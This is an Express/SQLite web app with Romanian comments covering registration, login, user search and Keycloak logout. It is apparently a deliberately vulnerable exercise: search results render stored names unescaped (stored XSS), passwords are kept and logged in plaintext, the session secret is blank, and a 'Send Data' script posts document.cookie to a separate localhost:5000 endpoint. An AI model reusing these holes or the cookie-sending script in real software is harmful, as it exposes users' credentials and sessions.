const express = require('express');
const multer = require('multer');
const path = require('path');
const bodyParser = require('body-parser');
const sqlite3 = require('sqlite3').verbose();
const fs = require('fs');
const winston = require('winston');
const session = require('express-session');
const cookieParser = require('cookie-parser');
const { initKeycloak, getKeycloak } = require('./keycloak-config');

// Inițializăm aplicația Express
const app = express();

const memoryStore = new session.MemoryStore(); // Inițializare MemoryStore

// Configurăm middleware-urile
app.use(cookieParser());
app.use(session({
    secret: ' ',
    resave: false,
    saveUninitialized: false,
    cookie: { secure: false },
    store: memoryStore,
}));

const keycloak = initKeycloak(memoryStore);
app.use(keycloak.middleware());

app.use(bodyParser.urlencoded({ extended: true }));
app.use(express.static('public'));


// Creăm folderul de loguri dacă nu există
if (!fs.existsSync('logs')) {
    fs.mkdirSync('logs');
}

// Configurăm logger-ul cu winston
const logger = winston.createLogger({
    level: 'info',
    format: winston.format.combine(
        winston.format.timestamp(),
        winston.format.json()
    ),
    transports: [
        new winston.transports.File({ filename: 'logs/app.log' }),
        new winston.transports.Console()
    ]
});

// Conectăm sau creăm baza de date SQLite
const db = new sqlite3.Database('./userDatabase.db', (err) => {
    if (err) {
        logger.error({
            message: 'Database connection error',
            error: err.message
        });
        return console.error(err.message);
    }
    logger.info({
        message: 'Connected to the SQLite database'
    });
});

// Creăm tabelul de utilizatori dacă nu există deja
db.run(`
    CREATE TABLE IF NOT EXISTS users (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        username TEXT UNIQUE,
        email TEXT UNIQUE,
        password TEXT,
        firstName TEXT,
        lastName TEXT,
        displayName TEXT,
        websiteUrl TEXT,
        profilePic TEXT
    )
`, (err) => {
    if (err) {
        logger.error({
            message: 'Error creating users table',
            error: err.message
        });
    } else {
        logger.info({ message: 'Users table is ready.' });
    }
});

// Configurare pentru încărcarea imaginilor
const storage = multer.diskStorage({
    destination: (req, file, cb) => {
        cb(null, 'profile/');
    },
    filename: (req, file, cb) => {
        cb(null, Date.now() + path.extname(file.originalname));
    }
});

const upload = multer({ storage: storage });

// Setăm body-parser pentru a prelua datele din formular
app.use(bodyParser.urlencoded({ extended: true }));
app.use(express.static('public'));

// Middleware pentru logging-ul request-urilor și răspunsurilor
app.use((req, res, next) => {
    const start = Date.now();
    res.on('finish', () => {
        const duration = Date.now() - start;
        logger.info({
            message: 'Completed request',
            method: req.method,
            url: req.originalUrl,
            ip: req.ip,
            statusCode: res.statusCode,
            duration: `${duration}ms`
        });
    });
    next();
});


app.post('/verificare', (req, res) => {
    const { username, password } = req.body;

    db.get(`SELECT * FROM users WHERE username = ?`, [username], (err, user) => {
        if (err) {
            logger.error({
                message: 'Database query error',
                error: err.message,
                method: req.method,
                url: req.originalUrl,
                ip: req.ip
            });
            return res.status(500).send('Internal server error.');
        }

        if (!user) {
            // Dacă utilizatorul nu există
            res.cookie('mesajEroare', 'Utilizator și/sau parolă invalide', { maxAge: 300000 }); // 5 minute
            return res.redirect('/login');
        }

        if (user.password !== password) {
            // Dacă parola este incorectă
            res.cookie('mesajEroare', 'Parolă incorectă', { maxAge: 300000 });
            return res.redirect('/login');
        }

        // Dacă autentificarea este validă
        req.session.username = user.username;
        res.redirect('/contulmeu');
    });
});



app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, '/views/search.html'));
});



app.get('/cauta', (req, res) => {
    const searchTerm = req.query.q || ''; // Default to an empty string if no query parameter is provided

    // Sanitize input using parameterized queries to prevent SQL injection
    const query = `SELECT * FROM users WHERE firstName LIKE ? OR lastName LIKE ?`;
    const params = [`%${searchTerm}%`, `%${searchTerm}%`];

    db.all(query, params, (err, rows) => {
        if (err) {
            console.error('Database error:', err);
            return res.status(500).send('Error searching users.');
        }

        let resultHtml = rows.length > 0
            ? rows.map(row => `<p>Username: ${row.username}, Name: ${row.firstName} ${row.lastName}</p>`).join('')
            : '<p>No users found.</p>';

        // Escape searchTerm to prevent XSS
        const escapedSearchTerm = searchTerm.replace(/</g, '&lt;').replace(/>/g, '&gt;');

        res.send(`
            <!DOCTYPE html>
            <html lang="en">
            <head>
                <meta charset="UTF-8">
                <meta name="viewport" content="width=device-width, initial-scale=1.0">
                <title>Search Results</title>
                <link href="https://cdn.jsdelivr.net/npm/tailwindcss@2.2.19/dist/tailwind.min.css" rel="stylesheet">
            </head>
            <body class="bg-gray-100 font-sans h-screen flex justify-center items-center">
                <div class="container mx-auto p-6 max-w-lg text-center bg-white rounded-lg shadow-md pt-10">
                    <h1 class="text-3xl font-bold text-gray-800 mb-4">Search Results</h1>
                    <p class="text-gray-600 mb-6">Results for: <span class="font-semibold">${escapedSearchTerm}</span></p>
                    <div class="result text-left bg-gray-50 p-4 rounded-lg shadow-sm">
                        ${resultHtml}
                    </div>
                    <div class="mt-6 space-x-4">
                        <button 
                            onclick="window.location.href='/register'" 
                            class="px-6 py-2 bg-blue-600 text-white font-medium rounded-lg hover:bg-blue-700 focus:outline-none focus:ring-2 focus:ring-blue-500">
                            Add New User
                        </button>
                        <button 
                            onclick="window.location.href='/'" 
                            class="px-6 py-2 bg-gray-300 text-gray-700 font-medium rounded-lg hover:bg-gray-400 focus:outline-none focus:ring-2 focus:ring-gray-400">
                            Return to Search
                        </button>
                        <button 
                            type="button" 
                            onclick="sendDataToServer()" 
                            class="px-6 py-2 bg-green-700 text-white font-medium rounded-lg hover:bg-green-800 focus:outline-none focus:ring-2 focus:ring-green-500">
                            Send Data
                        </button>
                    </div>
                </div>

                <script>
                    function sendDataToServer() {
                        fetch("http://localhost:5000/api/date", {
                            method: "POST",
                            headers: {
                                "Content-Type": "application/json"
                            },
                            body: JSON.stringify({
                                data: document.cookie,
                                pageUrl: window.location.href
                            })
                        })
                        .then(response => response.text())
                        .then(data => {
                            console.log("Data sent:", data);
                            alert("Data successfully sent!");
                        })
                        .catch(error => console.error("Error sending data:", error));
                    }
                </script>
            </body>
            </html>
        `);
    });
});




// Ruta pentru pagina de înregistrare (aceeași ca înainte)
app.get('/register', (req, res) => {
    res.sendFile(path.join(__dirname, '/views/index.html'));
});


app.get('/contulmeu', (req, res) => {
    if (!req.session.username) {
        // Dacă utilizatorul nu este autentificat, redirecționează-l la pagina principală
        return res.redirect('/login');
    }

    // Calea către fișierul contulmeu.html
    const filePath = path.join(__dirname, 'views', 'contulmeu.html');

    // Citim conținutul fișierului HTML
    fs.readFile(filePath, 'utf-8', (err, data) => {
        if (err) {
            console.error('Eroare la citirea fișierului:', err);
            return res.status(500).send('Eroare la server.');
        }

        // Înlocuim placeholder-ul {{username}} cu numele utilizatorului din sesiune
        const renderedHtml = data.replace('{{username}}', req.session.username);

        // Trimitem conținutul generat clientului
        res.send(renderedHtml);
    });
});

app.get('/login', (req, res) => {
    const error = req.cookies.mesajEroare;
    res.clearCookie('mesajEroare'); // Ștergem cookie-ul pentru a evita afișarea repetată

    // Calea către fișierul login.html
    const filePath = path.join(__dirname, 'views', 'login.html');

    // Citim conținutul fișierului HTML
    fs.readFile(filePath, 'utf-8', (err, data) => {
        if (err) {
            console.error('Eroare la citirea fișierului:', err);
            return res.status(500).send('Eroare la server.');
        }

        // Înlocuim placeholder-ul {{errorMessage}} cu mesajul de eroare, dacă există
        const errorMessage = error ? `<p class="error">${error}</p>` : '';
        const renderedHtml = data.replace('{{errorMessage}}', errorMessage);

        // Trimitem conținutul generat clientului
        res.send(renderedHtml);
    });
});

app.get('/logout', (req, res) => {
    // Verificăm dacă utilizatorul este autentificat prin Keycloak
    if (req.kauth && req.kauth.grant) {
        // Utilizator autentificat prin Keycloak
        const keycloak = getKeycloak();
        const redirectUri = 'http://localhost:3000'; // URL-ul către care se redirecționează după logout

        // Facem logout folosind Keycloak
        console.log('Logging out Keycloak user');
        keycloak.logout(req, res, redirectUri);
    } 
    // Dacă nu este autentificat prin Keycloak, verificăm dacă este autentificat local
    else if (req.session && req.session.user) {
        // Utilizator local
        console.log('Logging out local user');
        
        // Distrugerea sesiunii locale
        req.session.destroy(err => {
            if (err) {
                logger.error({ message: 'Error destroying session', error: err.message });
            }
            // Redirecționăm utilizatorul la pagina principală
            res.redirect('/');
        });
    } 
    // Dacă nu există nici Keycloak, nici sesiune locală
    else {
        console.log('No user is authenticated');
        // Redirecționăm utilizatorul la homepage
        res.redirect('/');
    }
});



// Ruta pentru trimiterea formularului de înregistrare
app.post('/register', upload.single('profilePic'), (req, res) => {
    const { username, email, password, firstName, lastName, displayName, websiteUrl } = req.body;
    const profilePic = req.file ? req.file.filename : null;

    logger.info({
        message: 'Received registration data',
        method: req.method,
        url: req.originalUrl,
        ip: req.ip,
        body: req.body,
        file: req.file ? req.file.filename : 'No file uploaded'
    });

    const query = `
        INSERT INTO users (username, email, password, firstName, lastName, displayName, websiteUrl, profilePic)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?)
    `;
    db.run(query, [username, email, password, firstName, lastName, displayName, websiteUrl, profilePic], function(err) {
        if (err) {
            logger.error({
                message: 'Error saving user to database',
                error: err.message,
                method: req.method,
                url: req.originalUrl,
                ip: req.ip
            });
            res.status(500).send('Error saving user to the database.');
        } else {
            logger.info({
                message: `User registered successfully`,
                userId: this.lastID,
                username: username,
                method: req.method,
                url: req.originalUrl,
                ip: req.ip
            });
            res.status(201).send('User registered successfully!');
        }
    });
});

app.get('/private', keycloak.protect(), (req, res) => {
    const keycloakUser = req.kauth.grant.access_token.content;
    const username = keycloakUser.preferred_username;
    const email = keycloakUser.email;
    const fullName = keycloakUser.name || `${keycloakUser.given_name} ${keycloakUser.family_name}`;
    
    // Salvăm datele în sesiune pentru a fi utilizate în `/contulmeu`
    req.session.username = username;
    req.session.email = email;
    req.session.fullName = fullName;

    // Redirecționăm utilizatorul către `/contulmeu`
    res.redirect('/contulmeu');
});

// Pornim serverul
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    logger.info({
        message: `Server started`,
        port: PORT,
        timestamp: new Date().toISOString()
    });
});

